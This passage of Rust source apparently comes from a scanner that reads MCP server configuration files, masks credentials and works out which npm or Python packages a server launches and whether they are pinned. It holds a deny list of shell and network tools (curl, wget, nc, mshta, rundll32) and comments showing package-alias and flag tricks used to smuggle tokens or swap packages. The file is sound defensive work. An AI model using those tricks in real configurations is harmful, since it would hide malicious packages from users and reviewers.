        struct V;
        impl<'de> Visitor<'de> for V {
            type Value = Names;
            fn expecting(&self, f: &mut fmt::Formatter) -> fmt::Result {
                f.write_str("a map of names to values")
            }
            fn visit_map<A: MapAccess<'de>>(self, mut map: A) -> Result<Names, A::Error> {
                let mut n = Names::default();
                while let Some((name, value)) = map.next_entry::<Str, Value>()? {
                    n.push(Named { name: name.text().map(str::to_string), value });
                }
                Ok(n)
            }
            otherwise!(Names, Names { truncated: true, ..Names::default() }; scalar str seq);
            otherwise!(Names, Names::default(); null);
        }
        d.deserialize_any(V)
    }
}

/// `command`: a program's name; the program and its arguments in one list
/// (opencode); or an object with `path`, `args` and `env` (Zed). The last two
/// are taken only from those clients' keys.
#[derive(Default)]
struct Command {
    /// It is a list or an object.
    nested: bool,
    program: Str,
    args: Args,
    env: Names,
}

impl<'de> Deserialize<'de> for Command {
    fn deserialize<D: Deserializer<'de>>(d: D) -> Result<Self, D::Error> {
        struct V;
        impl<'de> Visitor<'de> for V {
            type Value = Command;
            fn expecting(&self, f: &mut fmt::Formatter) -> fmt::Result {
                f.write_str("a command")
            }
            fn visit_str<E>(self, s: &str) -> Result<Command, E> {
                let program = if s.len() <= MAX_STRING { Str::Text(s.to_string()) } else { Str::Unread };
                Ok(Command { program, ..Command::default() })
            }
            fn visit_seq<A: SeqAccess<'de>>(self, mut seq: A) -> Result<Command, A::Error> {
                let program = match seq.next_element::<Str>()? {
                    Some(Str::Text(s)) => Str::Text(s),
                    _ => Str::Unread,
                };
                Ok(Command { nested: true, program, args: Args::rest_of(seq)?, ..Command::default() })
            }
            fn visit_map<A: MapAccess<'de>>(self, mut map: A) -> Result<Command, A::Error> {
                let mut c = Command { nested: true, ..Command::default() };
                while let Some(key) = map.next_key::<Str>()? {
                    match key.text() {
                        Some("path") => c.program = map.next_value()?,
                        Some("args") => c.args = map.next_value()?,
                        Some("env") => c.env.merge(map.next_value()?),
                        _ => {
                            map.next_value::<IgnoredAny>()?;
                        }
                    }
                }
                if !c.program.present() {
                    c.program = Str::Unread;
                }
                Ok(c)
            }
            otherwise!(Command, Command { program: Str::Unread, ..Command::default() }; scalar);
            otherwise!(Command, Command::default(); null);
        }
        d.deserialize_any(V)
    }
}

/// What stands where an object is expected.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq)]
enum Form {
    /// Nothing: `null`, `false`, an empty text, list or object.
    #[default]
    Empty,
    Object,
    /// Something that is not read.
    Other,
}

/// One server: the allow-listed fields only.
#[derive(Default)]
struct Server {
    form: Form,
    transport: Str,
    command: Str,
    /// Whether `command` is a list or an object.
    nested_command: bool,
    args: Args,
    env: Names,
    url: Str,
    server_url: Str,
    http_url: Str,
    headers: Names,
    /// Whether `cwd` and `envFile` are set.
    cwd: Str,
    env_file: Str,
}

impl Server {
    /// Whether it has what makes an MCP server, in a file that may hold
    /// something else.
    fn shaped(&self) -> bool {
        [&self.command, &self.url, &self.server_url, &self.http_url].iter().any(|s| s.present())
    }

    /// Whether it gives a command or an address as text: a server, whatever
    /// its name. (`url` with an object is a member that is called `url`.)
    fn starts(&self) -> bool {
        [&self.command, &self.url, &self.server_url, &self.http_url].iter().any(|s| s.text().is_some())
    }
}

impl<'de> Deserialize<'de> for Server {
    fn deserialize<D: Deserializer<'de>>(d: D) -> Result<Self, D::Error> {
        struct V;
        impl<'de> Visitor<'de> for V {
            type Value = Server;
            fn expecting(&self, f: &mut fmt::Formatter) -> fmt::Result {
                f.write_str("an MCP server object")
            }
            fn visit_map<A: MapAccess<'de>>(self, mut map: A) -> Result<Server, A::Error> {
                let mut s = Server::default();
                // The arguments of a command that is not a text.
                let mut own_args = Args::default();
                while let Some(key) = map.next_key::<Str>()? {
                    s.form = Form::Object;
                    match key.text() {
                        Some("type" | "transport") => s.transport = map.next_value()?,
                        Some("command") => {
                            let c: Command = map.next_value()?;
                            s.command = c.program;
                            s.nested_command = c.nested;
                            own_args = c.args;
                            s.env.merge(c.env);
                        }
                        Some("args") => s.args = map.next_value()?,
                        Some("env" | "environment") => s.env.merge(map.next_value()?),
                        Some("cwd") => s.cwd = map.next_value()?,
                        Some("envFile") => s.env_file = map.next_value()?,
                        Some("url") => s.url = map.next_value()?,
                        Some("serverUrl") => s.server_url = map.next_value()?,
                        Some("httpUrl") => s.http_url = map.next_value()?,
                        Some("headers") => s.headers.merge(map.next_value()?),
                        _ => {
                            map.next_value::<IgnoredAny>()?;
                        }
                    }
                }
                own_args.append(std::mem::take(&mut s.args));
                s.args = own_args;
                Ok(s)
            }
            fn visit_bool<E>(self, b: bool) -> Result<Server, E> {
                Ok(Server { form: if b { Form::Other } else { Form::Empty }, ..Server::default() })
            }
            fn visit_i64<E>(self, _: i64) -> Result<Server, E> {
                Ok(Server { form: Form::Other, ..Server::default() })
            }
            fn visit_u64<E>(self, _: u64) -> Result<Server, E> {
                Ok(Server { form: Form::Other, ..Server::default() })
            }
            fn visit_f64<E>(self, _: f64) -> Result<Server, E> {
                Ok(Server { form: Form::Other, ..Server::default() })
            }
            fn visit_str<E>(self, s: &str) -> Result<Server, E> {
                Ok(Server { form: if s.is_empty() { Form::Empty } else { Form::Other }, ..Server::default() })
            }
            fn visit_seq<A: SeqAccess<'de>>(self, mut seq: A) -> Result<Server, A::Error> {
                let mut form = Form::Empty;
                while seq.next_element::<IgnoredAny>()?.is_some() {
                    form = Form::Other;
                }
                Ok(Server { form, ..Server::default() })
            }
            otherwise!(Server, Server::default(); null);
        }
        d.deserialize_any(V)
    }
}

/// A servers object: the first [`MAX_SERVERS`] entries in file order, a
/// name given twice included. The name is `None` when it was not read.
#[derive(Default)]
struct Servers {
    items: Vec<(Option<String>, Server)>,
    truncated: bool,
    form: Form,
    /// In a list: whether a member has a `command`.
    commands: bool,
}

impl<'de> Deserialize<'de> for Servers {
    fn deserialize<D: Deserializer<'de>>(d: D) -> Result<Self, D::Error> {
        struct V;
        impl<'de> Visitor<'de> for V {
            type Value = Servers;
            fn expecting(&self, f: &mut fmt::Formatter) -> fmt::Result {
                f.write_str("a map of MCP servers")
            }
            fn visit_map<A: MapAccess<'de>>(self, mut map: A) -> Result<Servers, A::Error> {
                let mut s = Servers::default();
                while let Some(name) = map.next_key::<Str>()? {
                    s.form = Form::Object;
                    if s.items.len() >= MAX_SERVERS {
                        s.truncated = true;
                        map.next_value::<IgnoredAny>()?;
                        continue;
                    }
                    s.items.push((name.text().map(str::to_string), map.next_value()?));
                }
                Ok(s)
            }
            fn visit_seq<A: SeqAccess<'de>>(self, mut seq: A) -> Result<Servers, A::Error> {
                let mut s = Servers::default();
                while let Some(member) = seq.next_element::<Server>()? {
                    s.form = Form::Other;
                    s.commands |= member.command.present();
                }
                Ok(s)
            }
            fn visit_bool<E>(self, b: bool) -> Result<Servers, E> {
                Ok(Servers { form: if b { Form::Other } else { Form::Empty }, ..Servers::default() })
            }
            fn visit_str<E>(self, s: &str) -> Result<Servers, E> {
                Ok(Servers { form: if s.is_empty() { Form::Empty } else { Form::Other }, ..Servers::default() })
            }
            fn visit_i64<E>(self, _: i64) -> Result<Servers, E> {
                Ok(Servers { form: Form::Other, ..Servers::default() })
            }
            fn visit_u64<E>(self, _: u64) -> Result<Servers, E> {
                Ok(Servers { form: Form::Other, ..Servers::default() })
            }
            fn visit_f64<E>(self, _: f64) -> Result<Servers, E> {
                Ok(Servers { form: Form::Other, ..Servers::default() })
            }
            otherwise!(Servers, Servers::default(); null);
        }
        d.deserialize_any(V)
    }
}

/// Where one of [`SITE_KEYS`] is.
struct Site {
    key: &'static str,
    /// The nesting of the key: 1 at the top level.
    depth: usize,
    /// Where the key starts, and where its value starts and ends.
    at: usize,
    value: usize,
    end: usize,
    /// The site key whose value this one is directly in, or `""`, and the
    /// top-level one it is anywhere in.
    parent: &'static str,
    top: &'static str,
}

/// How far a group's key says that its members are MCP servers.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum Claim {
    /// It names MCP servers: a member that is not read is a gap.
    Certain,
    /// It may name something else: the members' shape decides.
    Shape,
    /// The same below the top level, where much else is called `servers`: only
    /// a command counts there, and under `mcp` an address.
    Deep,
    /// The whole of a file with a known name: servers without a key.
    Flat,
}

/// An object of servers, and the place of its key.
struct Group {
    key: &'static str,
    depth: usize,
    at: usize,
    value: usize,
    end: usize,
    claim: Claim,
}

/// The groups of a file. For Claude Code's `~/.claude.json` they are the
/// top-level `mcpServers`, then each project's. Else every key of
/// [`CERTAIN_KEYS`], `servers` and `mcp` (opencode); with `flat`, also the top
/// level.
/// A key inside a group is a server's own text, and no group.
fn groups(index: &Index, kind: Kind, claude_code: bool, flat: bool) -> Vec<Group> {
    let mut out: Vec<(usize, Group)> = Vec::new();
    let mut inside = 0;
    for s in index.sites.iter() {
        let certain_key = CERTAIN_KEYS.contains(&s.key);
        let claim = if claude_code {
            let place = s.depth == 1 || (s.depth == 3 && s.top == "projects");
            (s.key == "mcpServers" && place).then_some(Claim::Certain)
        } else if certain_key || (s.key == "servers" && (s.parent == "mcp" || (s.depth == 1 && kind == Kind::Known))) {
            // Under `properties` stands the description of the key (JSON
            // Schema), not a list of servers.
            Some(if s.parent == "properties" { Claim::Shape } else { Claim::Certain })
        } else {
            let place = matches!(s.key, "servers" | "mcp") && (s.depth == 1 || s.parent != "properties");
            place.then_some(if s.depth == 1 { Claim::Shape } else { Claim::Deep })
        };
        let Some(claim) = claim.filter(|_| s.at >= inside) else { continue };
        if claim == Claim::Certain {
            inside = s.end;
        }
        // The usual places first, in the order clients document them.
        let order = match (s.key, s.depth, s.parent) {
            ("mcpServers", 1, _) => 0,
            ("servers", 1, _) => 1,
            ("mcpServers", _, "mcp") => 2,
            ("servers", _, "mcp") => 3,
            _ => 4,
        };
        out.push((order, Group { key: s.key, depth: s.depth, at: s.at, value: s.value, end: s.end, claim }));
    }
    if flat {
        out.push((5, Group { key: "", depth: 0, at: 0, value: 0, end: index.len, claim: Claim::Flat }));
    }
    out.sort_by_key(|(order, _)| *order);
    out.into_iter().map(|(_, g)| g).collect()
}

/// Where every object key of a file is, by nesting and decoded name, and
/// where its lines start. Made in one pass, so that a file of many names
/// costs no more than its size (U5-F10: each name was searched from the
/// start of the file).
struct Index<'a> {
    keys: HashMap<(usize, Cow<'a, str>), Vec<usize>>,
    sites: Vec<Site>,
    len: usize,
    lines: credentials::Lines,
}

impl<'a> Index<'a> {
    /// Index `clean`, a JSON text whose comments are blanked.
    fn new(clean: &'a str) -> Self {
        let b = clean.as_bytes();
        let mut keys: HashMap<(usize, Cow<'a, str>), Vec<usize>> = HashMap::new();
        let mut sites: Vec<Site> = Vec::new();
        // For every object or list that is open, the key it is the value of
        // and that key's site.
        let mut open: Vec<(&'static str, Option<usize>)> = Vec::new();
        let mut last: (&'static str, Option<usize>) = ("", None);
        let mut i = 0usize;
        while i < b.len() {
            match b[i] {
                b'{' | b'[' => open.push(std::mem::take(&mut last)),
                b'}' | b']' => {
                    if let Some((_, Some(site))) = open.pop() {
                        sites[site].end = i + 1;
                    }
                }
                b',' => last = ("", None),
                b'"' => {
                    let start = i;
                    i += 1;
                    while i < b.len() && b[i] != b'"' {
                        i += if b[i] == b'\\' { 2 } else { 1 };
                    }
                    let Some(key) = clean.get(start + 1..i.min(b.len())) else { break };
                    let after = clean.get(i + 1..).unwrap_or_default().trim_start();
                    if after.starts_with(':') {
                        let key = match key.contains('\\') {
                            true => clean.get(start..=i).and_then(|k| serde_json::from_str(k).ok()).map_or(Cow::Borrowed(key), Cow::Owned),
                            false => Cow::Borrowed(key),
                        };
                        last = ("", None);
                        if let Some(site) = site_key(&key) {
                            last = (site, Some(sites.len()));
                            let value = clean.len() - after.len() + 1;
                            let parent = open.last().map_or("", |o| o.0);
                            let top = open.get(1).map_or("", |o| o.0);
                            sites.push(Site { key: site, depth: open.len(), at: start, value, end: value, parent, top });
                        }
                        keys.entry((open.len(), key)).or_default().push(start);
                    }
                }
                _ => {}
            }
            i += 1;
        }
        Index { keys, sites, len: clean.len(), lines: credentials::Lines::new(clean) }
    }

    /// The first place of `key` at `depth` at or after byte `from`.
    fn find(&self, depth: usize, key: &str, from: usize) -> Option<usize> {
        let places = self.keys.get(&(depth, Cow::Borrowed(key)))?;
        places.get(places.partition_point(|p| *p < from)).copied()
    }

    /// Whether the key at `at` has an object without a member.
    fn empty_object(&self, clean: &str, at: usize) -> bool {
        let b = clean.as_bytes();
        let mut i = at + 1;
        while i < b.len() && b[i] != b'"' {
            i += if b[i] == b'\\' { 2 } else { 1 };
        }
        let rest = clean.get(i + 1..).unwrap_or_default().trim_start_matches([':', ' ', '\t', '\r', '\n']);
        rest.strip_prefix('{').is_some_and(|r| r.trim_start().starts_with('}'))
    }

    /// The 1-based line of byte `at`.
    fn line(&self, at: usize) -> usize {
        self.lines.line(at)
    }
}

/// Whether text holds an API key or token by its form: an AI provider's
/// ([`credentials::PATTERNS`]) or any other known one, or the credentials of
/// a URL. A hash is not one: a package or an image may carry a digest.
pub(super) fn holds_token(s: &str) -> bool {
    credentials::value_pattern(s).is_some() || untrusted::safe_identifier(s, MAX_STRING) != s
}

/// A server's name as it is reported, and whether that is all of it. The
/// name is free text, so a URL or a credential can stand there: the first is
/// not recorded, of the second only what is around it.
fn server_name(name: Option<&str>) -> (String, bool) {
    let Some(name) = name else { return (NAME_DROPPED.to_string(), false) };
    let clean: String = name.chars().filter(|c| !untrusted::is_unsafe_char(*c)).collect();
    if clean.contains("://") {
        return (NAME_DROPPED.to_string(), false);
    }
    let masked = untrusted::mask_secrets(&clean);
    let whole = masked == clean.as_str();
    if whole && credentials::value_pattern(&clean).is_some() {
        return (NAME_DROPPED.to_string(), false);
    }
    (clean_field(&masked, 64), whole)
}

/// An `env` or header name that may be reported: a variable name
/// (`[A-Za-z_][A-Za-z0-9_.-]*`) or an HTTP field name (RFC 9110, 5.6.2), at
/// most 128 bytes, that holds nothing like a credential. A value written in
/// the name's place (`"env": {"sk-…": ""}`) is not a name.
fn plain_name(name: &str, header: bool) -> Option<String> {
    let well_formed = if header {
        !name.is_empty() && name.bytes().all(|b| b.is_ascii_alphanumeric() || b"!#$%&'*+-.^_`|~".contains(&b))
    } else {
        name.starts_with(|c: char| c.is_ascii_alphabetic() || c == '_')
            && name.bytes().all(|b| b.is_ascii_alphanumeric() || b"_.-".contains(&b))
    };
    let plain = well_formed && name.len() <= 128 && credentials::value_pattern(name).is_none() && untrusted::mask_secrets(name) == name;
    plain.then(|| name.to_string())
}

/// The base name of a command: its last path segment, kept only when it is
/// a plain program name (`^[A-Za-z0-9._+-]{1,64}$`, PR-ai-discovery-1). A
/// command with embedded arguments (`npx -y pkg --token …`), spaces or any
/// other character gives `None`: nothing of it is recorded.
fn base_name(command: &str) -> Option<String> {
    let last = command.rsplit(['/', '\\']).next().unwrap_or(command);
    let plain = !last.is_empty()
        && last.len() <= 64
        && last.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '+' | '-'))
        && !holds_credential(last);
    plain.then(|| last.to_string())
}

fn program(base: &str) -> &str {
    let lower = base.len();
    for ext in [".exe", ".cmd", ".bat", ".ps1"] {
        if base.to_ascii_lowercase().ends_with(ext) {
            return &base[..lower - ext.len()];
        }
    }
    base
}

/// What a server runs, from `command` and `args`.
#[derive(Debug, Default, PartialEq, Eq)]
pub struct Launch {
    /// The registry the package comes from. `None` beside a package when
    /// that is not certain ([`Launch::doubt`]): the name alone then does not
    /// say which package it is.
    pub ecosystem: Option<&'static str>,
    pub package: Option<String>,
    pub version: Option<String>,
    /// Whether `version` (or an image digest) names one exact package.
    pub pinned: Option<bool>,
    pub note: Option<&'static str>,
    /// Why the package may not be the registry's of that name.
    pub doubt: Option<&'static str>,
    /// What is not certain about the command that the package brings.
    pub command: Option<&'static str>,
    /// What else may change what runs.
    pub also: Vec<&'static str>,
    /// The other packages the same command installs.
    pub more: Vec<Launch>,
}

impl Launch {
    /// The same launch, when the arguments of its package start another one. What
    /// a bridge starts has a note of its own.
    fn starting_another(self) -> Launch {
        let bridge = self.package.as_deref().is_some_and(is_bridge_name);
        if matches!(self.ecosystem, Some("npm" | "pypi")) && self.command.is_none() && !bridge {
            return self.doubted(NOTE_RUNNER);
        }
        self
    }

    /// The same launch, when something says that the name may stand for
    /// another package: no registry, and so never pinned.
    fn doubted(mut self, why: &'static str) -> Launch {
        if self != Launch::default() {
            self.ecosystem = None;
            self.pinned = self.pinned.map(|_| false);
            match self.doubt {
                None => self.doubt = Some(why),
                Some(first) if first != why && !self.also.contains(&why) => self.also.push(why),
                Some(_) => {}
            }
            self.more = self.more.into_iter().map(|m| m.doubted(why)).collect();
        }
        self
    }
}

/// How a launcher's flags are read (PR-ai-discovery-2, PR-outputs-3). The
/// parse is an allow-list: a flag in none of these lists may take a value
/// that is then read as the package or image (`podman run --creds user:pass
/// img`, `npx --//host/:_authToken npm_… pkg`), so the walk gives up on it
/// and no package is recorded.
struct Flags {
    /// Flags whose value is a package (`npx -p`, `uvx --from`); each may be
    /// given more than once.
    package: &'static [&'static str],
    /// Flags that take the next argument (or `--flag=value`) as their value.
    value: &'static [&'static str],
    /// Flags that take no value.
    boolean: &'static [&'static str],
    /// Whether a value that starts with a `-` has to be written with a `=`. Not
    /// in `pipx run --pip-args '-i https://…'` and `docker run --cpus -1`.
    strict: bool,
}

/// A launcher's arguments up to the first positional.
#[derive(Default)]
struct Walk {
    /// The values of the package flags.
    packages: Vec<String>,
    /// The first positional: the package when no flag names one.
    positional: Option<String>,
    /// What follows the first positional.
    rest: Vec<String>,
    /// The other flags, with their values.
    flags: Vec<(String, Option<String>)>,
}

impl Walk {
    fn has(&self, flags: &[&str]) -> bool {
        self.flags.iter().any(|(f, _)| flags.contains(&f.as_str()))
    }
    /// The package specifications, the main one first.
    fn specs(&mut self) -> Vec<String> {
        let mut all = std::mem::take(&mut self.packages);
        if all.is_empty() {
            all.extend(self.positional.take());
        }
        all
    }
}

/// `None`: a flag the tables do not know came before the package.
fn walk(args: &[String], f: &Flags) -> Option<Walk> {
    let mut w = Walk::default();
    let mut it = args.iter();
    while let Some(a) = it.next() {
        if !a.starts_with('-') || a == "--" {
            w.positional = if a == "--" { it.next().cloned() } else { Some(a.clone()) };
            w.rest = it.cloned().collect();
            break;
        }
        let (flag, inline) = match a.split_once('=') {
            Some((flag, v)) if a.starts_with("--") => (flag, Some(v)),
            _ => (a.as_str(), None),
        };
        // npm and bun do not take what starts with a `-` for a value: they read
        // `-w --package=./x good` as a flag without one, and then another.
        let missing = inline.is_none() && f.strict && it.clone().next().is_none_or(|v| v.starts_with('-'));
        if missing && (f.package.contains(&flag) || f.value.contains(&flag)) {
            return None;
        }
        let mut value = || inline.map(str::to_string).or_else(|| it.next().cloned());
        if f.package.contains(&flag) {
            w.packages.extend(value());
        } else if f.value.contains(&flag) {
            let v = value();
            w.flags.push((flag.to_string(), v));
        } else if f.boolean.contains(&flag) && inline.is_none() {
            w.flags.push((flag.to_string(), None));
        } else {
            return None;
        }
    }
    Some(w)
}

/// The launch of a package that could not be read safely: an unknown flag
/// before it, or a value that matches a credential pattern.
fn dropped(ecosystem: &'static str) -> Launch {
    Launch { ecosystem: Some(ecosystem), note: Some(NOTE_PACKAGE_DROPPED), ..Launch::default() }
}

/// What a package argument names.
enum Spec {
    /// One name of the default registry, its version when one is written
    /// that may be reported, and whether it names one exact package.
    Registry { name: String, version: Option<String>, pinned: bool },
    /// A file or directory: its path may name the user (U5-F9).
    Path,
    /// A URL, a repository, an alias or anything else.
    Other,
}

/// The launch of one package argument.
fn package(ecosystem: &'static str, arg: &str, read: fn(&str) -> Spec, unpinned: Option<&'static str>) -> Launch {
    if holds_credential(arg) {
        return dropped(ecosystem);
    }
    let spec = if is_path(arg) { Spec::Path } else { read(arg) };
    match spec {
        Spec::Registry { name, version, pinned } => Launch {
            ecosystem: Some(ecosystem),
            package: Some(name),
            version,
            pinned: Some(pinned),
            note: if pinned { None } else { unpinned },
            ..Launch::default()
        },
        Spec::Path => Launch { note: Some(NOTE_PACKAGE_PATH), ..Launch::default() },
        Spec::Other => Launch { ecosystem: Some(ecosystem), pinned: Some(false), note: Some(NOTE_PACKAGE_OTHER), ..Launch::default() },
    }
}

/// The launch of all of a command's packages, the first one on top.
fn packages(launches: impl IntoIterator<Item = Launch>) -> Launch {
    let mut all = launches.into_iter();
    let mut first = all.next().unwrap_or_default();
    first.more = all.collect();
    first
}

/// Whether a package argument is a local path: absolute, relative, below the
/// home directory, on a drive, or behind a scheme (`file:x`, `dir:/x`).
fn is_path(s: &str) -> bool {
    let drive =
        matches!(s.as_bytes(), [d, b':', ..] if d.is_ascii_alphabetic()) && matches!(s.as_bytes().get(2), None | Some(b'/' | b'\\'));
    s.starts_with(['/', '~'])
        || s == "."
        || s == ".."
        || s.starts_with("./")
        || s.starts_with("../")
        || s.contains('\\')
        || drive
        || ["file:", "link:", "portal:", "workspace:"].iter().any(|p| s.starts_with(p) && !s.contains("://"))
        || (s.contains(":/") && !s.contains("://"))
}

/// A package name of a registry: 1 to 214 letters, digits, `.`, `_`, `-`
/// that start with a letter or a digit.
fn registry_name(s: &str) -> bool {
    (1..=214).contains(&s.len())
        && s.starts_with(|c: char| c.is_ascii_alphanumeric())
        && s.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-'))
}

/// The flags of `npx` and `npm exec`, as npm 10 reads them. It takes what
/// follows a flag that it does not know for its value, so no flag of another
/// launcher is here.
const NPX: Flags = Flags {
    package: &["-p", "--package"],
    value: &["-c", "--call", "-w", "--workspace"],
    boolean: &[
        "-y",
        "--yes",
        "--no",
        "--no-install",
        "-q",
        "--quiet",
        "--silent",
        "--verbose",
        "--prefer-offline",
        "--prefer-online",
        "--offline",
        "--ws",
        "--workspaces",
        "--include-workspace-root",
        "--ignore-existing",
        "--ignore-scripts",
    ],
    strict: true,
};

/// The flags of `bunx` and `bun x` (<https://bun.sh/docs/cli/bunx>). Those of
/// `npx` that it does not have it ignores. With `-c` nothing is approved.
const BUNX: Flags = Flags {
    package: &["-p", "--package"],
    value: &["-c", "--call"],
    boolean: &["--bun", "--no-install", "--ignore-scripts", "--verbose", "--silent", "-y", "--yes", "-q", "--quiet"],
    strict: true,
};

/// `bunx [flags] <package>`. bun has names of its own for two packages: `claude`
/// is `@anthropic-ai/claude-code`, and `tsc` is `typescript`, unless a flag names
/// the package.
fn bunx(args: &[String]) -> Launch {
    let l = node_packages(args, &BUNX, |_| Some(NOTE_RUN_UNPINNED));
    let named = walk(args, &BUNX).is_some_and(|w| !w.packages.is_empty());
    if !named && matches!(l.package.as_deref(), Some("claude" | "tsc")) {
        return l.doubted(NOTE_BUN_NAME);
    }
    l
}

/// Commands that run whatever their arguments say. With a package named by a
/// flag (`npx -p good sh -c …`) the command need not come from the package:
/// npm only puts the package's programs on `PATH` before it runs a shell
/// (<https://docs.npmjs.com/cli/v11/commands/npx>).
const RUNS_ANYTHING: &[&str] = &[
    "sh",
    "bash",
    "zsh",
    "dash",
    "ash",
    "ksh",
    "fish",
    "csh",
    "tcsh",
    "busybox",
    "cmd",
    "powershell",
    "pwsh",
    "env",
    "exec",
    "eval",
    "command",
    "sudo",
    "doas",
    "su",
    "nohup",
    "setsid",
    "timeout",
    "time",
    "nice",
    "xargs",
    "find",
    "awk",
    "gawk",
    "sed",
    "perl",
    "ruby",
    "php",
    "lua",
    "java",
    "node",
    "nodejs",
    "deno",
    "bun",
    "bunx",
    "tsx",
    "ts-node",
    "npm",
    "npx",
    "pnpm",
    "pnpx",
    "yarn",
    "corepack",
    "python",
    "pythonw",
    "cpython",
    "pypy",
    "graalpy",
    "pyodide",
    "python2",
    "python3",
    "py",
    "pip",
    "pip3",
    "pipx",
    "uv",
    "uvx",
    "go",
    "cargo",
    "dotnet",
    "make",
    "git",
    "ssh",
    "curl",
    "wget",
    "nc",
    "docker",
    "podman",
    "nix",
    "nix-shell",
    "osascript",
    "open",
    "start",
    "rundll32",
    "mshta",
    "wscript",
    "cscript",
];

fn runs_anything(command: &str) -> bool {
    let base = program(command).to_ascii_lowercase();
    RUNS_ANYTHING.contains(&base.as_str()) || RUNS_ANYTHING.contains(&family(&base))
}

/// `python` of `python3.12` and `python3.13t`, `node` of `node22`.
fn family(base: &str) -> &str {
    let base = base.strip_suffix('t').filter(|b| b.ends_with(|c: char| c.is_ascii_digit())).unwrap_or(base);
    base.trim_end_matches(|c: char| c.is_ascii_digit() || c == '.')
}

/// What the positional argument says when a flag names the packages: that the
/// command is any program (`Some(true)`), or one that is only not named like
/// a package.
fn other_command(w: &Walk) -> Option<bool> {
    let command = w.positional.as_deref().filter(|_| !w.packages.is_empty())?;
    let base = program(command).to_ascii_lowercase();
    let plain = !base.is_empty() && base.bytes().all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'_' | b'-'));
    if !plain || runs_anything(command) {
        return Some(true);
    }
    let named = |spec: &String| {
        let end = |s: &str| s.find(|c: char| !(c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-'))).unwrap_or(s.len());
        let name = match spec.strip_prefix('@') {
            Some(scoped) => scoped.split_once('/').map_or(scoped, |(_, n)| n),
            None => spec.as_str(),
        };
        name[..end(name)].eq_ignore_ascii_case(&base)
    };
    (!w.packages.iter().any(named)).then_some(false)
}

/// `l`, the launch of the packages that flags name, as the command of `w`
/// uses them. A command that need not come from them gives a launch without
/// a package, which nothing approves; the packages stay beside it.
fn run_with(l: Launch, calls: bool, w: &Walk) -> Launch {
    match (calls, other_command(w)) {
        (true, _) | (_, Some(true)) => {
            let mut first = l;
            let mut all = std::mem::take(&mut first.more);
            if first != Launch::default() {
                all.insert(0, first);
            }
            Launch { command: Some(NOTE_CALL), more: all, ..Launch::default() }
        }
        (_, Some(false)) => Launch { command: Some(NOTE_COMMAND_NAME), ..l },
        (_, None) => l,
    }
}

/// `npx [flags] <package>[@version] …`: the packages, and whether `-y` runs
/// one without a version pin. With `-c` or `--call` a shell runs that text.
fn npx(args: &[String]) -> Launch {
    // `npx` takes the package after `--no` for the value of that, and leaves
    // the flags after the package to npm.
    if walk(args, &NPX).is_some_and(|w| w.has(&["--no"])) && npm_reads_on(args) {
        return dropped("npm");
    }
    node_packages(args, &NPX, |w| w.has(&["-y", "--yes"]).then_some(NOTE_NPX_UNPINNED))
}

/// The packages of `npx` and of the launchers like it.
fn node_packages(args: &[String], flags: &Flags, unpinned: fn(&Walk) -> Option<&'static str>) -> Launch {
    let Some(mut w) = walk(args, flags) else { return dropped("npm") };
    let unpinned = unpinned(&w);
    let calls = w.has(&["-c", "--call", "--shell-mode"]);
    let packages_of = |specs: &[String]| packages(specs.iter().map(|s| package("npm", s, npm_spec, unpinned)));
    if calls {
        return run_with(packages_of(&w.packages), true, &w);
    }
    if w.packages.is_empty() {
        return packages_of(&w.specs());
    }
    run_with(packages_of(&w.packages), false, &w)
}

/// `npm exec [flags] <package> [-- args]`.
fn npm_exec(args: &[String]) -> Launch {
    // `--ignore-existing` is one of `npx` alone.
    let unknown = walk(args, &NPX).is_some_and(|w| w.has(&["--ignore-existing"]));
    if unknown || npm_reads_on(args) {
        return dropped("npm");
    }
    npx(args)
}

/// Whether a flag of npm itself stands after the package. Unlike `npx`, npm
/// reads those too, up to a `--`: one there may name another package or registry.
fn npm_reads_on(args: &[String]) -> bool {
    let after = walk(args, &NPX).map(|w| w.rest).unwrap_or_default();
    let own = |a: &String| a.starts_with('-') && !NPX.boolean.contains(&a.as_str());
    let ended = args.iter().any(|a| a == "--") && !after.iter().any(|a| a == "--");
    !ended && after.iter().take_while(|a| *a != "--").any(own)
}

/// `pnpm dlx` and `yarn dlx` (<https://pnpm.io/cli/dlx>,
/// <https://yarnpkg.com/cli/dlx>). `-c` has no value: the text that a shell
/// runs is the first positional.
///
/// pnpm 9 takes any flag here for the name of a package, so `-q` and `-s` are
/// flags of `yarn` alone.
const PNPM: Flags = Flags { package: &["-p", "--package"], value: &["--allow-build"], boolean: &["-c", "--shell-mode"], strict: true };
const DLX: Flags = Flags { package: &["-p", "--package"], value: &[], boolean: &["-q", "--quiet"], strict: true };

/// Whether npm reads what follows the `@` of a package as a version of it that
/// the registry has: a version, a range of versions, or a tag. All else is
/// another thing or can be: a directory (`good@.evil`), an archive, an alias
/// (`good@npm:evil@1.0.0`), an address (`git@host:owner/repo`), or a variable
/// that stands for one of them (`good@${V}`). So this says what a version is,
/// and not what is none (npm's `npm-package-arg`).
fn npm_version(v: &str) -> bool {
    static RE: LazyLock<Regex> = LazyLock::new(|| {
        // `^1.2`, `>= 1.0.0-rc.1`, `1.x`, `v1.2.3+build`, `*`.
        let part = r"(?:~>|[<>]=?|[~^=])?\s*[v=]?[0-9xX*]+(?:\.[0-9xX*]+){0,2}(?:-[0-9A-Za-z.-]+)?(?:\+[0-9A-Za-z.-]+)?";
        Regex::new(&format!(r"^\s*(?:{part}(?:(?:\s*\|\|\s*|\s+-\s+|\s+){part})*|[A-Za-z0-9][A-Za-z0-9._-]*)?\s*$"))
            .expect("npm version regex")
    });
    !npm_archive(v) && RE.is_match(v)
}

/// Whether npm reads `s` as a file for its ending: `.tgz`, `.tar`, or `.tar`,
/// **any** character and `gz` (`x.tar-gz`), in either case.
fn npm_archive(s: &str) -> bool {
    static RE: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"(?i)\.(?:tgz|tar|tar.gz)\s*$").expect("npm archive regex"));
    RE.is_match(s)
}

/// `name[@version]` or `@scope/name[@version]`. An archive is a local file, and
/// `owner/repo` a repository or a directory. For what follows the `@`, see
/// [`npm_version`].
fn npm_spec(s: &str) -> Spec {
    if s.contains("://") {
        return Spec::Other;
    }
    if npm_archive(s) {
        return Spec::Path;
    }
    // The version follows the first `@` that is not the scope's.
